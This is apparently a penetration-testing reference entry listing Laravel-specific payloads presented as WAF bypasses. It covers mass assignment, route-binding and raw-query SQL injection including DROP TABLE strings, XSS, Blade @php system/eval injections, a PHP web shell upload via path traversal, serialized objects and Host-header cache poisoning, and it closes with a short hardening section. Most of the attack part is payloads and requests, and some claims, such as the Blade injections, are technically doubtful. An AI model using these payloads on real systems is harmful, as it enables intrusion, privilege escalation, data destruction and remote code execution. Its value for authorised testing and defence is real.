---
id: WAF-TECH-003
title: Laravel WAF Bypass Payloads
category: Technology-Specific Bypasses
target_framework: Laravel
framework_versions: "8.x - 11.x"
severity_range: Medium-Critical
---

# Laravel WAF Bypass Payloads

## Framework-Specific Attack Surface

Laravel characteristics affecting WAF bypass:
- **Route Model Binding** - Automatic Eloquent injection
- **Mass Assignment** - `$fillable` / `$guarded`
- **Blade Templates** - `{{ }}` (escaped), `{!! !!}` (raw)
- **Eloquent ORM** - Query builder, raw queries
- **Signed URLs** - `url()->signedRoute()`
- **Encryption** - `encrypt()` / `decrypt()`, `Crypt::`
- **Serialization** - `serialize()` / `unserialize()` in cookies
- **Debug Mode** - `.env` `APP_DEBUG=true` exposes stack traces

---

## 1. Mass Assignment

### `$fillable` Bypass
```bash
# If model uses $fillable without proper restrictions
POST /api/users
{
  "name": "attacker",
  "email": "attacker@evil.com",
  "password": "secret",
  "is_admin": true,          # Mass assignment
  "role_id": 1,              # Role escalation
  "email_verified_at": "2024-01-01 00:00:00"
}

# Nested mass assignment (hasOne/hasMany)
POST /api/users
{
  "name": "attacker",
  "profile": {
    "bio": "hacked",
    "is_verified": true      # Nested mass assignment
  }
}

# JSON API mass assignment
POST /api/users
Content-Type: application/vnd.api+json

{
  "data": {
    "type": "users",
    "attributes": {
      "name": "attacker",
      "is_admin": true
    }
  }
}
```

### `$guarded` Bypass
```bash
# If only 'id' is guarded
POST /api/users
{
  "id": 1,              # Usually guarded
  "uuid": "new-uuid",   # Alternative primary key
  "email": "admin@evil.com",
  "is_admin": true
}

# Test alternative keys
{
  "user_id": 1,
  "user_uuid": "new-uuid",
  "is_admin": true
}
```

---

## 2. Route Model Binding Injection

### Implicit Binding
```bash
# Route: GET /users/{user}
# Controller: UserController::show(User $user)

# Test SQL injection via binding
GET /users/1' OR '1'='1
GET /users/1%20UNION%20SELECT%20*%20FROM%20users--

# Test NoSQL injection (if using MongoDB)
GET /users/{"$ne": null}

# Test UUID injection
GET /users/00000000-0000-0000-0000-000000000001' OR '1'='1
```

### Explicit Binding
```bash
# Route: GET /api/users/{user:id}
# Custom binding key

# Test alternative columns
GET /api/users/1' OR '1'='1
GET /api/users/admin'--
GET /api/users/1%00  # Null byte (older PHP)
```

### Custom Binding Logic
```bash
# If model uses resolveRouteBinding()
# Test custom query manipulation
GET /users/1' UNION SELECT * FROM users--
```

---

## 3. Eloquent Query Injection

### Raw Query Injection
```bash
# If controller uses raw queries
User::whereRaw("name = '$input'")->get();
DB::select("SELECT * FROM users WHERE name = '$input'");

# Payload
name: admin' OR '1'='1
name: admin'; DROP TABLE users; --

# Second-order injection
# First request stores payload
POST /api/users { "name": "admin'--" }
# Second request uses stored value in raw query
GET /api/search?q=admin
```

### Query Builder Injection
```bash
# where() with user input
User::where('name', $request->name)->get();

# Payload
name: admin' OR '1'='1

# Order by injection
User::orderBy($request->sort)->get();
sort: name; DROP TABLE users--

# whereIn injection
User::whereIn('id', $request->ids)->get();
ids: [1, 2, (SELECT 1 FROM users LIMIT 1)]
```

### Eloquent Relationship Injection
```bash
# hasMany/belongsTo with user input
$user->posts()->where('title', $request->search)->get();
# Payload in search: test' OR '1'='1

# with() eager loading
User::with(['posts' => function($q) use ($search) {
    $q->where('title', $search);
}])->get();
```

---

## 4. Blade Template Injection

### `{!! !!}` Raw Output
```blade
<!-- If developer uses {!! !!} instead of {{ }} -->
{!! $user->bio !!}

<!-- Payload -->
bio: <script>alert(1)</script>
bio: <img src=x onerror=alert(1)>
bio: <svg onload=alert(1)>
```

### `@php` Directive
```blade
@php
    $userInput = $request->input('search');
@endphp

<!-- Payload -->
search: @php system('id'); @endphp
search: @php eval($_GET['cmd']); @endphp
```

### Component Injection
```blade
<!-- If using anonymous components with user data -->
<x-alert :message="$userInput" />

<!-- Payload -->
message: <script>alert(1)</script>
message: {{ system('id') }}  <!-- If double-escaped incorrectly -->
```

### Stack Injection
```blade
@stack('scripts')
@push('scripts')
    <script>alert(1)</script>
@endpush

<!-- Payload in user input that gets pushed to stack -->
```

---

## 5. Signed URL / Encryption

### Signed URL Tampering
```bash
# Laravel signed URLs: url()->signedRoute('route', ['id' => 1])
# URL: /download/1?signature=abc123

# Test signature validation bypass
# 1. Remove signature
/download/1

# 2. Modify ID, keep signature
/download/2?signature=abc123

# 3. Test timing attack on signature
# 4. Test expired signature reuse
```

### Encryption/Decryption
```bash
# Laravel encrypt() uses AES-256-CBC with APP_KEY
# If APP_KEY leaked or weak

# Cookie decryption
# Laravel encrypts cookies by default
# Test padding oracle on encrypted cookies

# Serialized object in cookie
# If custom cookie serialization
O:8:"User":1:{s:4:"name";s:4:"admin";}
```

---

## 5. Debug Mode / Error Disclosure

### `APP_DEBUG=true`
```bash
# Trigger error to get stack trace
GET /api/users/1'  # SQL error
GET /api/users/invalid  # ModelNotFoundException
POST /api/users { invalid_json }  # Parse error

# Stack trace reveals:
# - Full file paths
# - Database credentials (sometimes)
# - Environment variables
# - Route definitions
# - Middleware stack
```

### Telescope / Debugbar
```bash
# If laravel/telescope or barryvdh/laravel-debugbar installed
GET /telescope
GET /_debugbar

# May be accessible in production
```

---

## 6. File Upload / Storage

### `store()` / `storeAs()`
```bash
# Controller: $request->file('avatar')->store('avatars')
# Test filename manipulation

# Payload in filename
filename: shell.php.jpg
filename: ../../../public/shell.php
filename: shell.php%00.jpg  # Null byte (PHP < 7.1)

# Payload in content
Content-Type: image/jpeg
<?php system($_GET['cmd']); ?>

# MIME type confusion
Content-Type: image/jpeg
# Actual content: PHP shell
```

### Signed Storage URLs
```bash
# Storage::temporaryUrl() / signedUrl()
# Test signature bypass
GET /storage/avatars/shell.php?signature=...
```

---

## 6. Cache / Session / Queue Injection

### Cache Poisoning
```php
// If cache key uses user input
Cache::remember($request->input('key'), 3600, function() { ... });

// Payload
key: evil_key
```

### Session Injection
```php
// If session data uses user input
session(['user_data' => $request->input('data')]);

// Payload
data: O:8:"User":1:{s:4:"name";s:5:"admin";}
```

### Queue Job Injection
```php
// If job payload uses user input
ProcessData::dispatch($request->input('payload'));

// Payload - serialized object with __destruct
O:8:"User":1:{s:4:"name";s:5:"admin";}
```

---

## 7. Validation Bypass

### Rule Manipulation
```bash
# If validation rules from user input
$validator = Validator::make($request->all(), $request->rules());

# Payload
rules[email]: required|email
rules[password]: required|min:1
```

### `sometimes` / `nullable` Bypass
```bash
# If conditional validation
$request->validate([
    'email' => 'sometimes|required|email',
]);

# Send without email field - passes
{ "name": "test" }
```

---

## 8. WAF-Specific Laravel Bypasses

### Cloudflare
```bash
# Cloudflare may cache Laravel routes
# Test cache poisoning
GET /api/users
Host: evil.com
X-Forwarded-Host: evil.com
```

### ModSecurity
```bash
# Test Laravel-specific paths
GET /api/users/1' OR '1'='1
POST /api/users { "is_admin": true }

# Test Blade injection
GET /page?bio=<script>alert(1)</script>
```

---

## 9. Verification Checklist

| Test | Payload | Expected Bypass |
|------|---------|-----------------|
| Mass Assignment | `is_admin: true` | Privilege escalation |
| Route Binding | `1' OR '1'='1` | SQLi / Data access |
| Raw Query | `admin'--` | SQLi |
| Blade Raw Output | `<script>alert(1)</script>` | XSS |
| Signed URL | Modified ID, same sig | Auth bypass |
| Debug Mode | Trigger 500 error | Info disclosure |
| File Upload | `shell.php.jpg` + PHP content | RCE |
| Mass Assignment Nested | `profile[is_verified]: true` | Nested escalation |

---

## 10. Configuration Hardening (Defense)

```php
// config/app.php
'debug' => env('APP_DEBUG', false),  // Always false in prod

// Model protection
// app/Models/User.php
protected $fillable = ['name', 'email', 'password'];
protected $guarded = ['id', 'is_admin', 'role_id', 'email_verified_at'];

// Or use $guarded = ['*']; and only allow specific
protected $guarded = ['*'];

// Or use mass assignment protection
public static function boot() {
    parent::boot();
    static::saving(function ($model) {
        $model->is_admin = false;  // Force override
    });
}

// Validation - always validate
// app/Http/Requests/StoreUserRequest.php
public function rules(): array {
    return [
        'name' => 'required|string|max:255',
        'email' => 'required|email|unique:users',
        'password' => 'required|string|min:8|confirmed',
        // NO is_admin, role_id, etc.
    ];
}

// Blade - always use {{ }} never {!! !!}
{{ $user->bio }}  // Safe - auto-escaped

// Signed URLs - verify
if (! $request->hasValidSignature()) {
    abort(401);
}

// Encryption - rotate APP_KEY regularly
// php artisan key:generate --force

// Disable debug in production
// .env
APP_DEBUG=false
APP_ENV=production
```

```php
// Middleware for mass assignment protection
// app/Http/Middleware/PreventMassAssignment.php
public function handle($request, Closure $next) {
    $guarded = ['is_admin', 'role_id', 'email_verified_at', 'password'];
    foreach ($guarded as $field) {
        $request->request->remove($field);
        $request->json()->remove($field);
    }
    return $next($request);
}
```
